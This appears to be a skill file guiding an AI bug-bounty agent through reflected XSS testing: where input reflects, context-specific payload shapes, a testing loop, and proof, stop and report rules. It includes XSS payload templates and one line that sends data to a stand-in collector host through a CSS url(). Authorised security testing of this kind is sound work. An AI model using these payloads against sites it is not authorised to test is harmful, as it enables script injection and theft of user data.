---
name: reflected-xss
description: "Use when input shows up in the immediate response or rendered page: reflected XSS context and proof."
---

# Reflected XSS

Use this lane when a marker comes back right away, in the response or rendered
page. Pin down the exact output context, break out of it with a payload built
for that context, and mutate until execution is proven or you hit a real
boundary.

**Load with:** `xss`. Load it now, before your first payload; it's the shared
core (control questions, value tiers, dry run, blocker routing, pressure states,
status rules, scripts). Also load `live-testing-policy`, and `waf-live-policy`
if filters, bot defenses, a WAF, sanitizers or parser quirks shape the test.

## Reflected XSS here

**Where to look.** More than query parameters, when the evidence supports it:
query values and parameter names, path segments and slugs, form body fields,
JSON keys and values, headers (`Referer`, `User-Agent`, `X-Forwarded-*`, custom
app headers), cookies reflected into templates or bootstrap data, and redirect
targets and other URL-bearing parameters.

**Control questions** (`xss` *Control first*, applied here):

- What touches the reflection before the browser sees it: a server encoder,
  template auto-escaping, a WAF or edge rule, client code? What does it read:
  `<`, quotes, the scheme, tag or handler names?
- Does the same value reflect elsewhere, in another context or encoding: another
  route, an error page, a JSON or API response, a second spot on the page?
- Can another input reach the same spot without the filter: a body field instead
  of the query, a path segment, a header, another content type?

## You see → read

| You see | Read |
| --- | --- |
| Many parameters or URLs to screen for reflections | [`tool-assisted-discovery.md`](../xss/references/tool-assisted-discovery.md) (Dalfox, BBH harnesses); the canary mapper in [`scripts/README.md`](../xss/scripts/README.md) |
| The marker reflects, you know the context, and you want shapes for it | [`payload-selection.md`](../xss/references/payload-selection.md) and the table in *Context decides the payload* below |
| A context-matched payload comes back encoded, stripped, or rewritten | [`payload-engineering.md`](../xss/references/payload-engineering.md) |
| An encoded, entity, Unicode, or charset form behaves differently at another layer | [`payload-engineering/parser-stage-character-variants.md`](../xss/references/payload-engineering/parser-stage-character-variants.md) |
| The payload draws a 403 or challenge that a plain marker doesn't | `waf-live-policy` to classify it; with a reproducible differential, `waf` plus [`waf-evasion.md`](../xss/references/waf-evasion.md); on Cloudflare, `cloudflare-xss` |
| A sanitizer or HTML/markdown renderer library (DOMPurify and the like) is named in JS, a bundle, a manifest or the response | [`technique-packs/sanitizer-library.md`](../xss/references/technique-packs/sanitizer-library.md); pin its version before testing it |
| The payload lands in an executable context, but an enforced CSP stops it | `csp-bypass` |
| The sanitizer or CSP keeps `<style>` or a `style` attribute while blocking script | `css-injection` |
| The bytes reflect, but the response is JSON, plain text, an image, or a download | [`content-type-coercion.md`](../xss/references/content-type-coercion.md) |
| Before bypass or takeover effort: does the link work for a victim without your cookie, storage, or header? | the dry run in [`xss-value.md`](../xss/references/xss-value.md) |

## Next

**Lane changed?** The value comes back on a later page or to another user →
`stored-xss`; it only reaches the page through client-side JS, or rides in the
hash, storage, or `postMessage` → `dom-xss`; it lands in a view you can't see,
like a support queue or log viewer → `blind-xss`. The shared core stays in
`xss`. Once a finding is captured → `impact-escalation`.

## Context decides the payload

Record where the marker lands, and don't choose payloads before you've
classified the context. The browser is already parsing; the only question is
**what you must escape to reach a position where script can run**, so the
payload follows from the context, not from a list.

| Context | What must be escaped first | Minimal shape |
|---|---|---|
| HTML text/body | nothing; introduce a tag | `<img src onerror=X>`, `<svg onload=X>` |
| quoted attribute | the quote, then add a handler | `" autofocus onfocus=X "` |
| unquoted attribute | nothing; whitespace starts a new attribute | ` autofocus onfocus=X ` |
| URL-bearing attribute | nothing; the scheme is the sink | `javascript:X`, `data:text/html,X` |
| inline JavaScript string | the string delimiter, then a statement | `';X;//` |
| JSON/bootstrap blob | the string, then the script element | `</script><svg onload=X>` |
| template literal | nothing; `${}` evaluates in place | `${X}` |
| CSS/style | the property, then a URL-accepting sink | `;background-image:url(//collector/?X)` |
| escaped response the client later decodes | nothing in the HTTP response; the client's decode restores it | encode so the server escaper passes it and the client decode undoes it |

Two rules do most of the work:

- **Handler choice is about interaction.** `onerror` on a broken `src` and
  `autofocus onfocus` both fire without a victim action; `onclick` and
  `onmouseover` need one, which may be fine for a stored admin view and useless
  for a one-shot link. Pick by what the delivery path can assume.
- **An element you don't need is cheaper than one you do.** `svg`/`img` with an
  event attribute survives many sanitizers that strip `script`, because the
  sanitizer models tags while the browser models the parse.

If a shape is blocked, ask **where the filter sits relative to the browser's
parse**: before it, and encoding may pass; after it, change the element or
handler rather than the encoding. That's the defense-thesis step
`injection-testing-policy` requires, applied here.

Reason like this, taking shapes from Ryushe's payload examples (via
`payload-selection.md`) and adapting them to the context:

- "I'm inside a quoted attribute, so I need a quote breakout plus a trigger."
- "The server encodes `<` but leaves quotes, so attribute injection may still
  work."
- "The raw response is escaped, but the frontend assigns it into `innerHTML`."
- "The WAF sees one decoding layer; the browser or backend may see another."
- "The query is encoded but the fragment stays raw in `location.toString()`."

## Testing loop

1. Send a marker with a unique token.
2. Compare raw HTTP and browser-rendered behavior for every selected source. If
   you can't get the rendered view, mark `Likely` or `Potential` and record the
   blocked proof step; encoding in the raw response is not a stop.
3. Pick a payload family that matches the exact context.
4. If it's blocked or encoded, mutate within the same family first.
5. Change family only when the response shows a parser or sanitizer difference
   worth exploring.
6. Confirm with browser verification or a target-owned checker.

**Deep runs.** `/hybrid`, `/hunter-loop`, URL-batch and route-cluster handoffs
need source/sink accounting, not just payload attempts:

- the exact source: parameter, path, header, body field, router state, or
  browser-only source
- the exact sink/context: text, quoted attribute, unquoted attribute, URL
  attribute, JSON/bootstrap blob, script/data island, XML/iframe string, or
  framework render path
- framework and defense clues, noted before choosing payloads:
  React/Vue/Angular, router/state hints, CSP, sanitizer behavior, WAF/challenge,
  and raw HTTP vs browser-rendered differences
- a representative context-matched family, recorded with `append_attempt(...)`
  in the resolved canonical stream
  `<lane>/attempts/_runs/<run-id>/attempts.jsonl`
- a stop or handoff once a browser-rendered observation in the tested context
  proves the value inert; don't pad coverage with unrelated polyglots

Get that stream from `resolve_attempts_path(...)`; don't derive folders from
class, payload family, target, parameter or input location, which are redacted
event metadata. See what was already tried, across runs, with
`bbh scripts/read_attempts.py --program <program> --lane <lane> --host <host> --class <class>`;
`--run-id <run> --json` gives one run's full records.

## Proof, stop, report

Confirmed reflected XSS needs execution proof: an `alert` or equivalent target
checker signal, a console side effect in a controlled browser, a DOM mutation
that proves script ran, or a target-owned lab checker success. Without browser
tooling, mark it `Likely` or `Potential` and record the blocked proof step.

Stop when the input is fully encoded in the tested browser context,
representative context-specific mutations give no signal, WAF or rate pressure
calls for a cooldown, or the next step would involve non-owned data, real users,
a repeat staff-facing submission (`live-testing-policy`), or out-of-scope
redirects.

Report the full URL, the parameter, header or body field, the reflected context,
payload, mutation family, browser proof status and stop reason.

## Scripts

`bbh skills/xss/scripts/xss_canary_mapper.py` maps canaries to reflections
across many inputs ([`scripts/README.md`](../xss/scripts/README.md)). It scans
responses, so fragment-borne flows are invisible to it; those belong to
`dom-xss`.
